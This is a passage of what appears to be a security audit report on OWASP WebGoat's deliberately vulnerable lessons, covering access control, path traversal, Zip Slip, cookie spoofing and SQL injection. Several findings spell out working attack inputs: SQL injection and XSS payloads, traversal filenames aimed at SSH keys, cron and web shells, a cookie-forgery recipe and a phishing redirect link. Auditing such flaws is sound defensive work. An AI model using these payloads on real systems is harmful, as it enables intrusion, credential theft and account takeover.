- **Explanation**: Both handlers call `userRepository.findAllUsers()` and render/serialize the entire user table without any check of the caller's identity or role (contrast with `usersFixed`, which explicitly requires `isAdmin()`). Any caller — including an unauthenticated or lowest-privilege session — can issue `GET /WebGoat/access-control/users` (HTML) or `GET -H "Accept/Content-Type: application/json" /WebGoat/access-control/users` to dump every account, including the administrative account, together with the material built from `PASSWORD_SALT_SIMPLE` (the password hash/digest displayed for each user). The attacker then cracks the offline hash and logs in as an administrator. This is a full authentication/authorization bypass chain via missing function-level access control plus sensitive-data exposure.

### [HIGH] Unauthenticated Account Creation with Mass Assignment / Privilege Escalation in addUser
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-915
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The same handler is mapped to both the unprotected path `access-control/users` and the "fixed" path `access-control/users-admin-fix`, so the access-control fix applied to the `GET` variant is completely bypassed on `POST`. There is no `@CurrentUsername`, no role check, and no ownership/authorization check whatsoever. The entity to persist is bound directly from the attacker-supplied JSON body (`@RequestBody User newUser`), so the attacker fully controls every persisted field — including the privileged attributes such as the admin flag and the password — and can then authenticate with the newly created elevated account (`{"username":"attacker","password":"x","admin":true}`). Even if the `admin` field were excluded, unauthenticated creation of arbitrary accounts is itself a complete authorization bypass.

### [MEDIUM] Sensitive Cryptographic Material (Password Digests) Returned to Any Caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:57`
- **CWE**: CWE-200
- **Evidence**:
```java
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: `DisplayUser` is constructed from the persistent `User` entity using the static salt `PASSWORD_SALT_SIMPLE`, and the resulting object (which carries the credential material needed to display/reproduce the stored password digest) is serialized straight into the HTTP response for every row in the table. Because the endpoint has no authorization gate (see above), an attacker obtains the offline-crackable digest of every account, including administrators, without ever needing a valid session. Storing/reusing a single application-wide static salt also means identical passwords produce identical digests, so a rainbow table or a single successful crack exposes many accounts at once.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated `url` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19`
- **CWE**: CWE-601
- **Evidence**:
```java
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is taken verbatim from the query string and concatenated into Spring's `redirect:` view prefix, which is emitted straight into the HTTP `Location` header of a 302 response. No allow‑list, host comparison, or relative‑path restriction is applied, so an attacker can craft a link such as `https://<host>/WebGoat/OpenRedirect/realRedirect?url=https://evil.example/phishing` (or `//evil.example/phishing`, or an attacker‑controlled domain that mimics the target's login page). Because the request originates from the trusted, legitimate origin, victims are far more likely to trust the subsequent redirect and enter credentials/personal data, enabling credential theft, phishing, OAuth/token leakage if any redirect carries parameters, and bypassing filters that only whitelist the application's own domains. The redirect is also useful to chain with other flaws (e.g., escaping a domain-restricted OAuth flow or bypassing naive referer/origin checks). Note this endpoint is not limited to the assignment scoring path — it is a live, unauthenticated redirect oracle reachable by any user.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Unrestricted file upload / path traversal via attacker‑controlled multipart filename

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type) — also CWE-22 (Path Traversal)
- **Evidence**:
```java
  @PostMapping(
      value = "/PathTraversal/profile-upload",
      consumes = ALL_VALUE,
      produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult uploadFileHandler(
      @RequestParam("uploadedFile") MultipartFile file,
      @RequestParam(value = "fullName", required = false) String fullName,
      @CurrentUsername String username) {
    return super.execute(file, fullName, username);
  }
```
- **Explanation**: This endpoint accepts an arbitrary multipart upload with no validation whatsoever at the controller boundary: the `MultipartFile` is bound with `consumes = ALL_VALUE` (any content type is accepted), there is no allow‑list on the file name/extension, no content‑type check, and no size check. The whole `MultipartFile` object — including the client‑supplied `Content-Disposition; filename="..."` value, which is fully attacker controlled — is handed straight to `super.execute(...)`, i.e. into the storage/write logic of `ProfileUploadBase`, where the original filename is used to build the destination path.

  Because the filename is attacker controlled and not normalized/contained, an authenticated user can send a request such as:

  ```
  POST /WebGoat/PathTraversal/profile-upload
  Content-Type: multipart/form-data; boundary=x

  --x
  Content-Disposition: form-data; name="uploadedFile"; filename="../../../../foo.jsp"
  ...
  --x
  ```

  or embed absolute paths / `..\` sequences in the filename, causing files to be written outside the intended profile‑picture directory (e.g. into the WebGoat home directory, other users' directories, or the web‑root). The impact is arbitrary file write on the server: overwriting application/configuration files (persistent tampering or DoS), planting web shells/scripts that are later executed (remote code execution where the write location is served/executed), or clobbering another user's data by traversing into their profile directory. The companion `GET /PathTraversal/profile-picture` endpoint then reads back from the same per‑user path, so an attacker can also use the write primitive to plant content that is served back to victims.

  Remediation: derive the storage name on the server side (e.g. `username + generated UUID + whitelisted extension`), reject any filename containing path separators or `..`, canonicalize and verify the resulting path stays inside the base directory (`Path.normalize().startsWith(baseDir)`), enforce an extension/MIME allow‑list, and store uploads in a location that is not executable or directly servable.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [CRITICAL] Path Traversal in profile upload filename allows arbitrary file write

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
    File uploadDirectory = cleanupAndCreateDirectoryForUser(username);

    try {
      var uploadedFile = new File(uploadDirectory, fullName);
      uploadedFile.createNewFile();
      FileCopyUtils.copy(file.getBytes(), uploadedFile);

      if (attemptWasMade(uploadDirectory, uploadedFile)) {
        return solvedIt(uploadedFile);
      }
```
- **Explanation**: `fullName` is taken straight from the request and concatenated into a `File` path with no sanitisation, no canonicalisation and no containment check against `uploadDirectory`. A value such as `../../webapps/ROOT/shell.jsp`, `../../../../home/user/.ssh/authorized_keys` or `../../../etc/cron.d/x` makes `new File(uploadDirectory, fullName)` resolve outside the intended directory, and `FileCopyUtils.copy(...)` then writes attacker-controlled bytes to that location (`createNewFile()` also creates missing parent files only when the parent already exists, but `../` traversal into existing directories works fully). The "cheat detection" in `attemptWasMade()` / `solvedIt()` runs **after** the write, so the traversal payload is persisted even when the response says the attempt failed. Depending on the deployment this yields arbitrary file overwrite (config/`.properties`, cron, SSH keys) or code execution if a JSP/JSPX path or a classpath/auto-loaded location is reachable, i.e. full remote code execution.

### [LOW] Recursive directory deletion driven by an unsanitised path component

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
    var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
    if (uploadDirectory.exists()) {
      FileSystemUtils.deleteRecursively(uploadDirectory);
    }
    Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is inserted into the filesystem path with no canonicalisation or containment validation, and the resulting directory is then destroyed with `FileSystemUtils.deleteRecursively`. Any flow that lets an attacker influence the user name (registration/user-management paths that allow `/`, `..\`, or URL-encoded `..%2f`, or a forged/legacy session token) turns a profile upload into arbitrary directory deletion outside `webGoatHomeDirectory`, causing permanent data loss / denial of service. The same unvalidated component is used for the read path in `getProfilePictureAsBase64` (line 103).

### [LOW] Image extension allow-list bypassed when serving the profile picture

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:107`
- **CWE**: CWE-20
- **Evidence**:
```java
    return Arrays.stream(profileDirectoryFiles)
        .filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
        .findFirst()
        .map(
            file -> {
              try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters the directory listing to `jpg`/`png`, but the lambda then opens `profileDirectoryFiles[0]` — the *first* entry of the unfiltered listing — instead of the matched `file`. The `jpg`/`png` allow-list is therefore ineffective: any file present in the user's profile directory (e.g. a file uploaded through the traversal above with a non-image name, or any file an attacker can place there) is read and returned to the client, and is served with `Content-Type: image/jpeg`, enabling content/type confusion and disclosure of files the filter was meant to exclude.

### [LOW] Filesystem path and internal exception details disclosed in responses

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:58`
- **CWE**: CWE-209
- **Evidence**:
```java
        return informationMessage(this)
            .feedback("path-traversal-profile-updated")
            .feedbackArgs(uploadedFile.getAbsoluteFile())
            .build();

      } catch (IOException e) {
        return failed(this).output(e.getMessage()).build();
      }
```
- **Explanation**: The absolute server-side path of the written file is echoed back to the user (and again at line 92 via `getCanonicalPath()`), and raw `IOException` messages are returned verbatim. This gives an attacker precise knowledge of the installation/deployment directory layout, which materially assists the arbitrary-write/traversal issue above (choosing valid `../` depths and overwrite targets) and leaks internal paths on I/O errors.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Bypassable path-traversal blacklist in profile upload "fix"
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
  public AttackResult uploadFileHandler(
      @RequestParam("uploadedFileFix") MultipartFile file,
      @RequestParam(value = "fullNameFix", required = false) String fullName,
      @CurrentUsername String username) {
    return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
  }
```
- **Explanation**: The "fixed" handler tries to neutralize directory traversal with a naive blacklist replacement of the literal string `../`. This is trivially bypassable, so the endpoint still performs an unvalidated filesystem path construction inside `ProfileUploadBase.execute(...)` (which builds the user directory/file path from `fullName`).

  - Nested-suffix bypass: `String.replace` performs a single left-to-right, non-recursive scan. Sending `fullName=....//` yields the characters `. . . . / /`; the substring at offset 2 (`../`) is removed, leaving `../` — a traversal sequence survives the "sanitization". Repeating the trick (`......//`, `....\/`, etc.) produces arbitrarily many `../` sequences, letting an attacker escape the intended `files/users/<username>` directory and create/overwrite arbitrary files (e.g. dropping a `.jsp`/HTML/`.xml` file anywhere under `webgoat.server.directory`, or overwriting configuration/other users' data).
  - Alternative separators: only the POSIX sequence `../` is filtered; `..\` (backslash) is treated as a separator on Windows deployments and by many path-normalization helpers, and encoded variants such as `%2e%2e%2f`/`%c0%ae%cf%89` or `..%252f` can slip through depending on the decoding layer, none of which the filter accounts for.

  The correct fix is to resolve the resulting path canonically (`Path.normalize()/toRealPath()`) and verify it stays inside the expected base directory, or better, to never use user-supplied data as a path component (derive the directory solely from the authenticated `username` and reject any path separators).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in `random-picture` bypassed by URL-encoded traversal sequences
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```java
      var queryParams = request.getQueryString();
      if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
        return ResponseEntity.badRequest()
            .body("Illegal characters are not allowed in the query params");
      }
      try {
        var id = request.getParameter("id");
        var catPicture =
            new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist filter inspects `HttpServletRequest.getQueryString()`, which is the **raw, still percent-encoded** query string, while the value actually used to build the `File` comes from `request.getParameter("id")`, which the container has already URL-decoded. An attacker therefore simply encodes the traversal markers: `GET /WebGoat/PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` (or `%2e%2e%5c` / `%5c` on Windows) contains neither a literal `..` nor `/`, so the check passes, and `getParameter` hands the decoder `../../path-traversal-secret` to the `File` constructor. Because `new File(parent, child)` resolves `..` components, the application walks out of the `PathTraversal/cats` directory. The subsequent `catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")` branch matches (only the last path element is checked) and streams the file contents back to the caller, so any `*.jpg` file anywhere on the filesystem reachable via traversal — including the "secret" written by `initAssignment()` into the WebGoat server directory — can be read by an unauthenticated request. Impact: arbitrary `.jpg`-suffixed file disclosure / sandbox escape from the intended image directory.

### [MEDIUM] Filesystem directory listing disclosed in 404 response
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-548
- **Evidence**:
```java
        return ResponseEntity.status(HttpStatus.NOT_FOUND)
            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
            .body(
                StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                    .getBytes());
```
- **Explanation**: When the requested file does not exist, the handler returns the names of every entry in the resolved parent directory. Combined with the traversal in `getProfilePicture`, an attacker can point `id` at any directory (`?id=%2e%2e%2f%2e%2e%2f..%2f..%2f<dir>%2fnonexistent`) and the response body leaks the full contents of that directory, even though `catPicture.exists()` was false — `listFiles()` is called on the *attacker-chosen* directory without any existence or containment validation. This gives unauthenticated enumeration of the server's filesystem layout (config/data directories, sibling lesson data, uploaded files), which is exactly the reconnaissance step needed to complete the traversal attack and to locate other sensitive files.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [CRITICAL] Zip Slip — arbitrary file write via unvalidated Zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
        ZipFile zip = new ZipFile(uploadedZipFile.toFile());
        Enumeration<? extends ZipEntry> entries = zip.entries();
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The entries of the user-uploaded archive are extracted with `new File(tmpZipDirectory, e.getName())` without any canonicalization or containment check. An attacker crafts a ZIP whose entry names contain traversal sequences (e.g. `../../../../etc/cron.d/payload`, `../../../tmp/.ssh/authorized_keys`, or paths inside the webapp to drop a webshell). `Files.copy` then writes attacker-controlled bytes to arbitrary locations on the filesystem, enabling remote code execution / persistent compromise. The fix is to resolve each entry against the target directory and verify the normalized path still starts with it before copying.

### [HIGH] Path traversal via client-supplied upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
        var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
        FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled (it is the `filename` from the multipart `Content-Disposition` header). The only validation is that the name ends with `.zip` (line 58), so a value such as `../../../../tmp/evil.zip` or an absolute path is accepted. `Path.resolve` returns the argument unchanged when it is absolute and otherwise concatenates it, so `FileCopyUtils.copy` writes the uploaded bytes outside the intended temporary directory. Combined with the Zip Slip above this gives an unauthenticated attacker arbitrary file write primitives on the server. The filename should be reduced to its base name (or replaced with a server-generated name) before being resolved against the target directory.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [CRITICAL] Authentication bypass via unsigned/forgeable session cookie (insecure session token)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87`
- **CWE**: CWE-347 (also CWE-287, CWE-565)
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The server derives the authenticated identity purely from the value of the client-supplied `spoof_auth` cookie. `EncDec.encode/decode` is reversible obfuscation (custom Base64-style mapping), not an encryption or MAC — there is no signature, no server-side session record, and no binding to the credentials supplied at login (line 49–53 skips the password check entirely as soon as a cookie is present). An attacker who can set or predict a cookie value (e.g. after a network sniff, XSS, subdomain cookie injection, or simply by re-encoding a username with the public encoder) can decode the cookie returned to any legitimate user, or trivially craft `EncDec.encode("admin")` / `EncDec.encode("tom")`, and be authenticated as any user in the `users` map — including the privileged `admin` and `tom` accounts. This is full authentication bypass and privilege escalation, with no credentials required.

### [HIGH] Authentication cookie issued without the HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```java
      String newCookieValue = EncDec.encode(lowerCasedUsername);
      Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
      newCookie.setPath("/WebGoat");
      newCookie.setSecure(true);
      response.addCookie(newCookie);
```
- **Explanation**: The session-establishing cookie is created with `Secure` and a path restriction but never with `setHttpOnly(true)` (nor an explicit `SameSite`). Because the cookie is readable from `document.cookie`, any injected script (or any third-party script/marketplace dependency loaded on the `/WebGoat` origin) can exfiltrate the `spoof_auth` value. Since the value is only obfuscated, the attacker can decode it or re-use it directly to authenticate as the victim, and — because the token is not signed — also escalate to `admin`. Session hijacking here is permanent for the lifetime of the token; the cookie also has no expiry, so it survives until browser close and is never invalidated server-side (`/SpoofCookie/cleanup` only tells the browser to drop it).

### [MEDIUM] Hardcoded credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798 (also CWE-259)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid account credentials (including an `admin`/`admin` account and a dedicated password for `tom`) are compiled into the artifact as plaintext constants. Anyone with access to the source, the deployed WAR/JAR (trivially decompiled — class files retain the string literals), or a stack trace/leak can authenticate directly via `/SpoofCookie/login` or forge the corresponding cookie. Passwords must be stored as salted hashes and the user store externalised, never embedded in code.

### [MEDIUM] Attacker-controlled cookie value and decoder exception reflected into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-79 (also CWE-209)
- **Evidence**:
```java
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    ...
      return failed(this)
          .feedback("spoofcookie.cookie-login")
          .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
          .build();
```
- **Explanation**: The `output` field is returned to the client and rendered into the lesson page, and it is populated with raw, unvalidated request data: the `spoof_auth` cookie value itself (line 101, embedded into a template that already contains HTML — `<br />`) and the raw text of the decoder exception (line 93), which is produced from attacker-supplied cookie bytes. An attacker can craft a cookie containing markup/script fragments and get the victim to submit it to `/SpoofCookie/login` (a POST that requires no CSRF protection and no authentication), yielding reflected XSS in the application origin — which, combined with the non-HttpOnly cookie above, directly leads to session theft. Reflection must be encoded/whitelisted and decoder errors must not echo input.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Authentication cookie protected by reversible obfuscation instead of a cryptographic MAC/signature
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The "protected" cookie is only base64(hex(reverse(username + SALT))). Every step (Base64, hex, string reversal) is a public, lossless transformation, so the cookie provides **no integrity/authentication** — it is obfuscation, not a keyed MAC or digital signature. An attacker can trivially decode any captured cookie to learn the user identity, and — critically — can recover the secret once at all: take any valid cookie, base64-decode → hex-decode → reverse, and the trailing 10 characters are the `SALT`; prefixing any chosen username (e.g. `admin`) with that recovered `SALT` and re-applying `encode`'s steps forges a cookie the server will accept. Since the value is also lower-cased, `admin`/`Admin` collide, widening forgery options. This yields full authentication bypass / privilege escalation by simply crafting the admin cookie. A keyed HMAC (e.g. `HmacSHA256` with a server-side secret) or a framework session must be used instead.

### [MEDIUM] Static, low-entropy shared "secret" appended in cleartext as the only protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-321
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The only "key" material is a 10-character alphabetic string (~46.5 bits) generated **once at class load** and then reused as-is for every user, every session and every JVM lifetime — it is never rotated and never combined with a server-side key store. Because the whole transform is public and reversible (see previous finding), this single value is directly readable from any issued cookie and then never changes, so compromising one session permanently compromises all cookies. A short, fixed, non-keyed secret used to "protect" authentication material is a hardcoded-key / weak-key construction: it must be replaced by a properly sized secret key used with a KDF or an HMAC.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via string concatenation into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
        query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
```java
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter (received unvalidated at `completed()` on line 44) is concatenated directly into the SQL statement and executed with a plain `Statement` on line 72. An attacker controls the closing quote and can append arbitrary SQL, e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --`, dumping credentials from another table, or use blind/boolean and time-based payloads (`' AND SLEEP(5) --`). This yields full read (and, depending on DB user privileges, write/execute) access to the backing database. The `unionQueryChecker` regex on line 65 is only a cosmetic blacklist used to pick a hint message and does not sanitize the input, so it provides no protection.

### [MEDIUM] Verbose database error and query disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:90`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (SQLException sqle) {
        return failed(this).output(sqle.getMessage() + YOUR_QUERY_WAS + query).build();
```
- **Explanation**: Raw `SQLException` messages (which contain the JDBC driver name, table/column names, and syntax context) plus the fully assembled query — including the attacker-supplied fragment — are returned in the HTTP response body. An attacker uses these errors as an oracle to enumerate the schema and confirm injection points, dramatically accelerating the SQL injection described above. The same pattern appears at line 59 (`e.getMessage() + ... + query`) and line 105, and the reflected input also increases the chance of unescaped reflection of user data into the lesson page.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via string concatenation into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
  protected AttackResult injectableQueryAvailability(String action) {
    StringBuilder output = new StringBuilder();
    String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The untrusted `action_string` request parameter (mapped directly from `@RequestParam` at line 43) is concatenated into the SQL statement and passed to `Statement.executeQuery` (line 56). Because the value is inserted inside a single-quoted `LIKE '%...%'` literal, an attacker can close the quote and append arbitrary SQL, e.g. `x%' UNION SELECT user_id, password, NULL FROM user_access_log; --`. The result set is then dumped straight back to the attacker via `generateTable(results)`, giving full read access to every table in the data source; depending on driver permissions, stacked statements / `UPDATE`/`DROP` style payloads (the code even branches on "table not found", so it is designed to be fed destructive payloads) can modify or destroy data. There is no allow-listing, escaping, or parameterized query, so the injection is fully exploitable by any unauthenticated/low-privileged user able to reach `/SqlInjection/attack10`.

### [HIGH] Reflected XSS through unescaped database error message in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:91`
- **CWE**: CWE-79
- **Evidence**:
```java
    } catch (Exception e) {
      return failed(this)
          .output("<span class='feedback-negative'>" + e.getMessage() + "</span>")
          .build();
    }
```
- **Explanation**: `e.getMessage()` — which for a JDBC driver typically echoes the failing statement, i.e. the attacker-supplied `action_string` — is concatenated directly into an HTML fragment that is returned in the `AttackResult.output` field and rendered as HTML by the lesson UI. An attacker crafts a payload containing markup (e.g. `%' ; <img src=x onerror=alert(document.cookie)>`), triggers the SQL error path (lines 75-93), and the payload executes in the victim's browser, enabling session/CSRF-token theft and authenticated actions. The identical unescaped sink appears at lines 78-83 in the `SQLException` branch.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via concatenated request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
  protected AttackResult injectableQuery(String login_count, String accountName) {
    String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` value comes straight from the HTTP request (`@RequestParam String userid`, line 39) and is concatenated into the SQL statement instead of being bound with a `?` placeholder (only `login_count` is bound via `query.setInt(1, count)`). Because the concatenated fragment is placed after the last bound parameter, no parameters follow it, so an attacker can terminate the predicate and append arbitrary SQL. Payloads such as `userid=1=1` (to widen the result set), `userid=1 UNION SELECT ... FROM system_users` (to read unrelated tables/credentials), or stacked statements / time‑based `'; WAITFOR DELAY ...` blind techniques (H2/DB dependent) are all reachable. Impact: full read (and potentially write/DDL) access to the database, credential and PII disclosure, and denial of service. The query text and DB error messages are additionally echoed back to the attacker (lines 104, 82), which makes error/union‑based extraction trivial.

### [HIGH] Reflected cross-site scripting through unescaped query/error echo in lesson output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
        } catch (Exception e) {
          return failed(this)
              .output(
                  "Could not parse: "
                      + login_count
                      + " to a number"
                      + "<br> Your query was: "
                      + queryString.replace("?", login_count))
              .build();
        }
```
- **Explanation**: Both user-supplied parameters are echoed verbatim into the HTML fragment returned in `AttackResult.output` — `login_count` at lines 57 and 61 (`queryString.replace("?", login_count)`), and `userid` indirectly via the `queryString` built at line 45. The output is deliberately treated as markup (note the hard-coded `<br>` tags) and is rendered as HTML in the lesson feedback panel, so a payload such as `login_count=<img src=x onerror=/*...*/>` (which also fails `Integer.parseInt`, hitting this branch) or `userid=<svg onload=...>` is executed in the victim's browser. Because the endpoint is a same-origin POST, an attacker can get a victim to submit a crafted form (or auto-submitting page) and run script in the WebGoat session: cookie/session theft, forcing further assignment submissions, and UI defacement/phishing. The same reflection also occurs on the SQL-error path (line 104) and the generic exception path (lines 108-115), so the sink is not limited to the parse-failure branch.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via string concatenation of request parameters

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";

      try (Connection connection = dataSource.getConnection()) {
        try {
          Statement statement =
              connection.createStatement(
                  ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE);
          log(connection, query);
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` come straight from the HTTP request (`@RequestParam`) and are concatenated into the SQL statement, which is then executed with a plain `Statement.executeQuery()` (no `PreparedStatement`, no parameter binding, no allow-list). An attacker fully controls the WHERE clause and, depending on the JDBC driver/configuration, the statement itself. For example `name=' OR '1'='1` (and `auth_tan=' OR '1'='1`) makes the query return every employee record; `name=' UNION SELECT ...` allows arbitrary data extraction from any table in the database (users, credentials, other lessons' data), and with drivers configured with `allowMultiQueries=true` or with stacked statements, destructive statements are also possible. Because the row count is echoed back and the full result set is dumped to the client, both boolean/error-free blind injection and full data exfiltration are achievable.

### [MEDIUM] Cross-site scripting: unescaped database values rendered as HTML

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
        results.beforeFirst();
        while (results.next()) {
          table.append("<tr>");
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
          }
          table.append("</tr>");
        }
```
- **Explanation**: `generateTable()` builds raw HTML by concatenating column values (`results.getString(i)`) and column names with no HTML/entity encoding, and the resulting string is returned to the client as the `output` field of the `AttackResult`, which the lesson UI renders as HTML. Combined with the injection flaw above, an attacker controls the executed query and therefore the content of the result set, e.g. `name=x' UNION SELECT '<script>...</script>','<img src=x onerror=...>',... ` — the attacker-supplied markup is injected verbatim into the page and executed in the victim's browser (session theft, actions performed as the logged-in user). Any value later stored in the queried table (e.g. through another lesson or an admin-controlled field) becomes stored XSS as well.

